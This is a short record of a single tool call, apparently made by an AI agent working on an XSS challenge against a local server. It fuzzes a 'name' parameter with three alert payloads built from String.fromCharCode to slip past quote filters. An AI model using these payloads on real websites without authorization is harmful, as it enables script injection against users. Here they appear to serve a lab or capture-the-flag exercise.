# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":3,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["alert(String.fromCharCode(39,88,83,83,39))","alert(String.fromCharCode(34,88,83,83,34))","alert([String.fromCharCode(88,83,83)])"]}},"identifier":"xss_quoted_arg_variants"}
```

